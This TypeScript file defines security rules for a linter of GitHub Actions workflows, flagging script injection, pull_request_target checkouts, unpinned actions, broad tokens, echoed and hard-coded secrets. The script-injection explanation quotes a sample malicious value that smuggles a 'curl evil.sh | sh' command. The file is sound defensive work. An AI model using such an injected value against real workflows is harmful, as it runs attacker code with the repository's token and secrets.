/**
 * GitHub Actions checks. Workflows and action.yml files are re-read with the adapter's
 * parser (`readGhaFiles`) so rules see the raw values and exact lines; hits go on the job
 * (or matrix box), the workflow box or the action node.
 *
 * Severity choices:
 * - script injection and pull_request_target + checkout of the PR head: high (a stranger
 *   runs code with your token and secrets);
 * - secrets written into the file: high;
 * - self-hosted runner on a trigger anyone can cause, write-all token, secret echoed: medium;
 * - third-party action on a tag: low (a branch / no ref: medium, it changes with every push).
 *   GitHub's own actions (`actions/*`, `github/*`) and local actions are not flagged: pinning
 *   them is good practice, but flagging every checkout would bury the real findings.
 * - no top-level permissions: low (depends on the repository default, often read/write).
 */
import type { Project } from '../model/build'
import { detectFormat } from '../adapters/detect'
import { readGhaFiles, SECRET_TOKEN, type GhaFile, type GhaStep } from '../adapters/githubActions'
import { parseUses, PUBLIC_TRIGGERS } from '../adapters/githubActionsCatalog'
import { isSecretLiteral, isSecretName } from './secrets'
import type { Hit, Rule } from './types'

type Obj = Record<string, unknown>
const asObj = (v: unknown): Obj => (v && typeof v === 'object' && !Array.isArray(v) ? (v as Obj) : {})

export function ghaFiles(p: Project): GhaFile[] {
  return readGhaFiles(p.files.filter((f) => !p.renderInputs.has(f.path) && detectFormat(f) === 'github-actions')).files
}

interface OwnedStep {
  file: GhaFile
  nodeId: string
  step: GhaStep
  /** path of the step in the YAML document */
  at: (string | number)[]
}

/** every step of every job and composite action, with the node it belongs to */
function allSteps(p: Project): OwnedStep[] {
  const out: OwnedStep[] = []
  for (const f of ghaFiles(p)) {
    for (const j of f.jobs) for (const s of j.steps) out.push({ file: f, nodeId: j.nodeId, step: s, at: ['jobs', j.key, 'steps', s.index] })
    for (const s of f.steps) out.push({ file: f, nodeId: f.id, step: s, at: ['runs', 'steps', s.index] })
  }
  return out
}

const perStep = (check: (s: OwnedStep) => Hit[]) => (p: Project) =>
  allSteps(p).flatMap((s) => check(s).map((h) => ({ file: s.file.path, ...h }))).filter((h) => p.nodes.has(h.nodeId))
const perFile = (check: (f: GhaFile) => Hit[]) => (p: Project) =>
  ghaFiles(p).flatMap((f) => check(f).map((h) => ({ file: f.path, ...h }))).filter((h) => p.nodes.has(h.nodeId))

/** `${{ … }}` contexts an outside contributor controls (issue / PR / comment text, branch names, commit messages) */
export const UNTRUSTED =
  /\bgithub\.(head_ref\b|event\.(issue\.(title|body)|pull_request\.(title|body|head\.(ref|label|repo\.default_branch))|comment\.body|review\.body|review_comment\.body|discussion\.(title|body)|pages\b[^}]*?\.page_name|commits\b[^}]*?\.(message|author\.(email|name))|head_commit\.(message|author\.(email|name)|committer\.(email|name))|workflow_run\.(head_branch|display_title|head_commit\.(message|author\.(email|name))|pull_requests\b[^}]*?\.head\.ref)))/

const EXPR = /\$\{\{([\s\S]*?)\}\}/g

/** 1-based line of `index` inside a step's script */
const runLine = (s: GhaStep, text: string, index: number) => (s.runStart ?? s.line) + (text.slice(0, index).match(/\n/g)?.length ?? 0)

const PR_HEAD = /github\.event\.pull_request\.head\.(sha|ref)|github\.head_ref|refs\/pull\//

export const GITHUB_ACTIONS_RULES: Rule[] = [
  {
    id: 'gha-pr-target-checkout', format: 'github-actions', severity: 'high', title: 'pull_request_target checks out the pull request',
    why: 'pull_request_target runs with a write token and the repository secrets, even for pull requests from forks. Checking out the pull request\'s code and building or testing it lets anyone who opens a PR run their code with those secrets ("pwn request").',
    fix: 'Use pull_request for anything that runs PR code. If you need secrets, split it: build in a pull_request workflow, upload an artifact, and handle it in a separate workflow_run workflow that never executes the PR code.',
    check: perStep(({ file, nodeId, step }) => {
      if (!('pull_request_target' in file.on)) return []
      const uses = step.uses ? parseUses(step.uses) : undefined
      const ref = String(asObj(step.obj.with).ref ?? '')
      if (uses?.action.toLowerCase() === 'actions/checkout' && PR_HEAD.test(ref)) return [{ nodeId, line: step.usesLine ?? step.line }]
      if (step.run && /\bgh\s+pr\s+checkout\b|\bgit\s+(fetch|checkout)\b[^\n]*(refs\/pull\/|github\.event\.pull_request\.head|github\.head_ref)/.test(step.run))
        return [{ nodeId, line: runLine(step, step.run, step.run.search(/\bgh\s+pr\s+checkout\b|\bgit\s+(fetch|checkout)\b/)) }]
      return []
    }),
  },
  {
    id: 'gha-script-injection', format: 'github-actions', severity: 'high', title: 'Untrusted input in a script',
    why: '${{ }} is pasted into the script before it runs. A pull request title, branch name, issue or comment body is chosen by whoever opens it, so a value like a"; curl evil.sh | sh; " runs their commands on the runner, with the job\'s token and secrets.',
    fix: 'Pass the value through an environment variable and quote it in the script:\n  env:\n    TITLE: ${{ github.event.pull_request.title }}\n  run: echo "$TITLE"',
    check: perStep(({ nodeId, step }) => {
      const hits: Hit[] = []
      const check = (text: string, line: (i: number) => number) => {
        for (const m of text.matchAll(EXPR)) {
          const u = UNTRUSTED.exec(m[1])
          if (u) hits.push({ nodeId, line: line(m.index ?? 0), title: `Untrusted ${u[0]} in a script` })
        }
      }
      if (step.run) check(step.run, (i) => runLine(step, step.run!, i))
      const uses = step.uses ? parseUses(step.uses) : undefined
      const script = asObj(step.obj.with).script
      if (uses?.action.toLowerCase() === 'actions/github-script' && typeof script === 'string') check(script, () => step.usesLine ?? step.line)
      return hits
    }),
  },
  {
    id: 'gha-unpinned-action', format: 'github-actions', severity: 'low', title: 'Third-party action not pinned to a commit',
    why: 'A tag like @v2 can be moved by the action\'s owner (or by an attacker who takes over their account) to code that steals your secrets; that happened to tj-actions/changed-files in 2025. Only a full commit SHA always means the same code.',
    fix: 'Pin to the full commit SHA and keep the version in a comment, e.g. uses: owner/action@<40-char sha> # v2.3.1 — Dependabot / Renovate keep such pins up to date.',
    check: (p) => {
      const hits: Hit[] = []
      const judge = (uses: string, nodeId: string, file: string, line: number) => {
        const r = parseUses(uses)
        if (r.local || r.firstParty || r.pin === 'sha' || r.pin === 'docker-digest') return
        const moving = r.pin === 'branch' || r.pin === 'none'
        hits.push({
          nodeId, file, line,
          title: r.docker ? `Container image ${r.action.replace(/^docker:\/\//i, '')} not pinned by digest` : moving ? `${r.action} follows ${r.ref ? `branch ${r.ref}` : 'its default branch'}` : `${r.action}@${r.ref} is not pinned to a commit`,
          ...(moving ? { severity: 'medium' as const, why: 'A branch (or no ref at all) changes with every push to the action\'s repository: each run may execute different code, including a malicious change, with your token and secrets.' } : {}),
        })
      }
      for (const s of allSteps(p)) if (s.step.uses) judge(s.step.uses, s.nodeId, s.file.path, s.step.usesLine ?? s.step.line)
      for (const f of ghaFiles(p)) for (const j of f.jobs) if (j.uses && /^[^./]/.test(j.uses)) judge(j.uses, j.nodeId, f.path, j.usesLine ?? j.line)
      return hits.filter((h) => p.nodes.has(h.nodeId))
    },
  },
  {
    id: 'gha-write-all', format: 'github-actions', severity: 'medium', title: 'Token has write access to everything',
    why: 'permissions: write-all lets every step (including third-party actions) push code, create releases, change issues and more. If any step is compromised, so is the repository.',
    fix: 'List only what the job needs, e.g.\npermissions:\n  contents: read\n  pull-requests: write',
    check: perFile((f) => {
      const hits: Hit[] = []
      if (f.obj.permissions === 'write-all') hits.push({ nodeId: f.id, line: f.keyLine(['permissions']) })
      for (const j of f.jobs) if (j.obj.permissions === 'write-all') hits.push({ nodeId: j.nodeId, line: f.keyLine(['jobs', j.key, 'permissions']) })
      return hits
    }),
  },
  {
    id: 'gha-no-permissions', format: 'github-actions', severity: 'low', title: 'No permissions: set for the job token',
    why: 'Without a permissions: block the token gets the repository / organisation default, which on older repositories is read/write on almost everything. Every action in the workflow can use it.',
    fix: 'Add a top-level default and widen it per job where needed:\npermissions:\n  contents: read',
    check: perFile((f) => {
      if (f.kind !== 'workflow' || f.obj.permissions !== undefined) return []
      const events = Object.keys(f.on)
      if (events.length === 1 && events[0] === 'workflow_call') return [] // the caller's permissions apply
      if (f.jobs.length && f.jobs.every((j) => j.obj.permissions !== undefined)) return []
      return [{ nodeId: f.id, line: f.onLine }]
    }),
  },
  {
    id: 'gha-secret-echo', format: 'github-actions', severity: 'medium', title: 'Secret printed in a script',
    why: 'GitHub masks exact secret values in logs, but not transformed ones (base64, split, JSON-escaped), and anyone with read access to the repository can read the logs. Printing a secret is how most of them leak.',
    fix: 'Don\'t print secrets. Pipe them straight into the tool that needs them (echo "$TOKEN" | docker login --password-stdin) or pass them as env: and let the program read them.',
    check: perStep(({ nodeId, step, file }) => {
      if (!step.run) return []
      // env names (step + job) whose value is a secret
      const job = file.jobs.find((j) => j.steps.includes(step))
      const secretEnv = Object.entries({ ...asObj(job?.obj.env), ...asObj(step.obj.env) })
        .filter(([, v]) => typeof v === 'string' && /\$\{\{\s*secrets\./.test(v))
        .map(([k]) => k)
      const hits: Hit[] = []
      let offset = 0
      for (const line of step.run.split('\n')) {
        const print = /(^|[;&|]\s*|\s)(echo|printf)\b/.exec(line)
        if (print) {
          const after = line.slice(print.index)
          const piped = /\|/.test(after) || /(^|[^>])>{1,2}\s*\S/.test(after.replace(/\d?>&\d/g, ''))
          const direct = /\$\{\{\s*secrets\./.test(after)
          const viaEnv = secretEnv.some((k) => new RegExp(`\\$\\{?${k}\\b`).test(after))
          if (!piped && (direct || viaEnv)) hits.push({ nodeId, line: runLine(step, step.run, offset) })
        }
        offset += line.length + 1
      }
      return hits
    }),
  },
  {
    id: 'gha-self-hosted-public', format: 'github-actions', severity: 'medium', title: 'Self-hosted runner on a public trigger',
    why: 'This job runs on your own machine and the workflow starts on events anyone can cause (pull requests, issues, comments). On a public repository a stranger\'s pull request can run code on that machine; non-ephemeral runners keep whatever it leaves behind.',
    fix: 'Use GitHub-hosted runners for untrusted triggers, or ephemeral (one job, then destroyed) self-hosted runners in an isolated network, and require approval for fork pull requests.',
    check: perFile((f) => {
      const pub = Object.keys(f.on).filter((e) => PUBLIC_TRIGGERS.has(e))
      if (!pub.length) return []
      return f.jobs.filter((j) => j.runsOn.some((r) => /self-hosted/i.test(r))).map((j) => ({ nodeId: j.nodeId, line: j.runsOnLine ?? j.line, why: `This job runs on your own machine and the workflow starts on ${pub.join(', ')}, which anyone can cause on a public repository. A stranger's pull request or comment can then run code on that machine; non-ephemeral runners keep whatever it leaves behind.` }))
    }),
  },
  {
    id: 'gha-literal-secret', format: 'github-actions', severity: 'high', title: 'Secret written into the workflow',
    why: 'The value is in the file, so everyone who can read the repository (and its whole git history) has it. Rotating it means editing code.',
    fix: 'Store it as a repository or environment secret and reference it: env:\n  API_TOKEN: ${{ secrets.API_TOKEN }}. Then rotate the leaked value.',
    check: perFile((f) => {
      const hits: Hit[] = []
      const owner = (line: number) => f.jobs.find((j) => line >= j.line && line <= j.endLine)?.nodeId ?? f.id
      const scanMap = (m: unknown, at: (string | number)[]) => {
        for (const [k, v] of Object.entries(asObj(m)))
          if (typeof v !== 'object' && isSecretName(k) && isSecretLiteral(String(v)) && !/\$\{\{/.test(String(v))) {
            const line = f.keyLine([...at, k])
            hits.push({ nodeId: owner(line), line, title: `Secret written into the workflow: ${k}` })
          }
      }
      scanMap(f.obj.env, ['env'])
      for (const j of f.jobs) {
        scanMap(j.obj.env, ['jobs', j.key, 'env'])
        scanMap(j.obj.with, ['jobs', j.key, 'with'])
        scanMap(asObj(j.obj.container).env, ['jobs', j.key, 'container', 'env'])
        // service containers are throwaway test databases: their passwords are not flagged
        for (const s of j.steps) {
          scanMap(s.obj.env, ['jobs', j.key, 'steps', s.index, 'env'])
          scanMap(s.obj.with, ['jobs', j.key, 'steps', s.index, 'with'])
        }
      }
      for (const s of f.steps) {
        scanMap(s.obj.env, ['runs', 'steps', s.index, 'env'])
        scanMap(s.obj.with, ['runs', 'steps', s.index, 'with'])
      }
      // token-shaped strings anywhere (GitHub / AWS / Slack / Stripe / GitLab tokens, private keys)
      f.content.replace(/\r\n?/g, '\n').split('\n').forEach((l, i) => {
        if (SECRET_TOKEN.test(l) && !hits.some((h) => h.line === i + 1)) hits.push({ nodeId: owner(i + 1), line: i + 1, title: 'Access token or private key written into the workflow' })
      })
      return hits
    }),
  },
]
